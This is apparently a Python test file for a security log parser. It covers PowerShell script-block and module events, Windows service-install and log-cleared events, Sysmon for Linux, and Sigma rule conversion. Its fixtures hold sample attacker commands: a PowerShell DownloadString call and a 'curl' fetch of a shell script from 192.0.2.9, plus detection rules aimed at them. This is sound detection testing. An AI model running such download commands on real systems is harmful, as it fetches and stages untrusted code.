# SPDX-License-Identifier: LicenseRef-PolyForm-Strict-1.0.0
# Copyright (c) 2026 Utsha Basak
"""PowerShell and System log events, and Sysmon for Linux (1.3), through the Windows parser."""

import json
from typing import Any

from prohori.parsers import ParseStats, WindowsSecurityParser, iter_text_lines
from prohori.rules import RuleEngine, compile_rule
from prohori.rules.sigma import convert_rule
from prohori.schema import Event

NS = "http://schemas.microsoft.com/win/2004/08/events/event"


def beat(event_id: int, provider: str, channel: str, data: dict[str, str]) -> str:
    return json.dumps(
        {
            "@timestamp": "2026-10-24T14:00:00.000Z",
            "winlog": {
                "channel": channel,
                "computer_name": "WS01.corp.example",
                "event_id": str(event_id),
                "provider_name": provider,
                "record_id": "11",
                "event_data": data,
            },
        }
    )


def parse(*lines: str) -> tuple[list[Event], ParseStats]:
    stats = ParseStats()
    parser = WindowsSecurityParser()
    return list(parser.parse(iter_text_lines(lines), source="t", stats=stats)), stats


PS = "Microsoft-Windows-PowerShell"
PS_CHANNEL = "Microsoft-Windows-PowerShell/Operational"
BLOCK = {
    "MessageNumber": "1",
    "MessageTotal": "1",
    "ScriptBlockText": "$c = New-Object Net.WebClient; $c.DownloadString('http://192.0.2.9/a')",
    "ScriptBlockId": "c5bb1a3e-0000-4000-8000-000000000001",
    "Path": "",
}


def test_script_block() -> None:
    (event,), stats = parse(beat(4104, PS, PS_CHANNEL, BLOCK))
    assert stats.errors == 0
    assert event.log_source == "windows-powershell"
    assert event.event.action == "powershell.script_block"
    assert event.script is not None
    assert event.script.text is not None
    assert "DownloadString" in event.script.text
    assert (event.script.part, event.script.parts) == (1, 1)
    assert event.script.path is None
    assert event.extra["provider"] == PS


def test_long_script_block_is_cut() -> None:
    (event,), _ = parse(beat(4104, PS, PS_CHANNEL, {**BLOCK, "ScriptBlockText": "x" * 9000}))
    assert event.script is not None
    assert len(event.script.text or "") == 8192
    assert event.extra["script_cut"] is True


def test_module_logging() -> None:
    data = {
        "ContextInfo": "Severity = Informational Host Name = ConsoleHost User = CORP\\alice",
        "Payload": 'CommandInvocation(Invoke-WebRequest): "Invoke-WebRequest"',
    }
    (event,), _ = parse(beat(4103, PS, PS_CHANNEL, data))
    assert event.event.action == "powershell.module"
    assert event.user.name == "CORP\\alice"
    assert event.script is not None
    assert "Invoke-WebRequest" in (event.script.text or "")


def test_system_log_service_and_cleared_log() -> None:
    service = {
        "ServiceName": "updater",
        "ImagePath": "C:\\Users\\Public\\upd.exe",
        "ServiceType": "user mode service",
        "StartType": "auto start",
        "AccountName": "LocalSystem",
    }
    cleared = {"SubjectUserName": "admin", "SubjectDomainName": "CORP", "Channel": "Application"}
    events, stats = parse(
        beat(7045, "Service Control Manager", "System", service),
        beat(104, "Microsoft-Windows-Eventlog", "System", cleared),
        beat(7045, "Some Other Provider", "System", service),  # the id alone is not enough
    )
    assert stats.errors == 0
    installed, wiped = events
    assert (installed.log_source, installed.event.action) == (
        "windows-system",
        "windows.service.installed",
    )
    assert installed.extra["service_image"] == "C:\\Users\\Public\\upd.exe"
    assert (wiped.event.action, wiped.event.category) == ("windows.log.cleared", "admin")
    assert wiped.extra["cleared_log"] == "Application"
    assert wiped.user.name == "admin"


def test_sysmon_for_linux_in_syslog() -> None:
    values = {
        "Image": "/usr/bin/curl",
        "CommandLine": "curl -s http://192.0.2.9/x.sh",
        "ParentImage": "/usr/bin/bash",
        "User": "www-data",
        "ProcessId": "4242",
    }
    data = "".join(f'<Data Name="{k}">{v}</Data>' for k, v in values.items())
    line = (
        "Oct 24 14:00:00 web01 sysmon: "
        f'<Event xmlns="{NS}"><System><Provider Name="Linux-Sysmon"/><EventID>1</EventID>'
        '<TimeCreated SystemTime="2026-10-24T14:00:00.000000Z"/>'
        "<Channel>Linux-Sysmon/Operational</Channel><Computer>web01</Computer></System>"
        f"<EventData>{data}</EventData></Event>"
    )
    (event,), stats = parse(line)
    assert stats.errors == 0
    assert event.event.action == "process.created"
    assert event.process is not None
    assert event.process.executable == "/usr/bin/curl"
    assert event.host == "web01"


def _sigma(logsource: dict[str, str], selection: dict[str, Any]) -> dict[str, Any]:
    result = convert_rule(
        {
            "title": "t",
            "id": "5f0c7a1e-0000-4000-8000-0000000000f1",
            "status": "test",
            "logsource": logsource,
            "detection": {"selection": selection, "condition": "selection"},
        }
    )
    assert result.converted, result.reason
    return result.rule


def test_converted_sigma_rules_fire() -> None:
    rules = [
        _sigma(
            {"product": "windows", "category": "ps_script"},
            {"ScriptBlockText|contains": "DownloadString"},
        ),
        _sigma(
            {"product": "windows", "service": "system"},
            {
                "Provider_Name": "Service Control Manager",
                "EventID": 7045,
                "ImagePath|contains": "\\Users\\Public\\",
            },
        ),
        _sigma({"product": "linux", "category": "process_creation"}, {"Image|endswith": "/curl"}),
    ]
    compiled = [compile_rule(r).rule for r in rules]
    assert all(c is not None for c in compiled)
    events, _ = parse(
        beat(4104, PS, PS_CHANNEL, BLOCK),
        beat(
            7045,
            "Service Control Manager",
            "System",
            {"ServiceName": "u", "ImagePath": "C:\\Users\\Public\\u.exe"},
        ),
    )
    alerts = list(RuleEngine([c for c in compiled if c is not None]).run(events))
    assert len(alerts) == 2
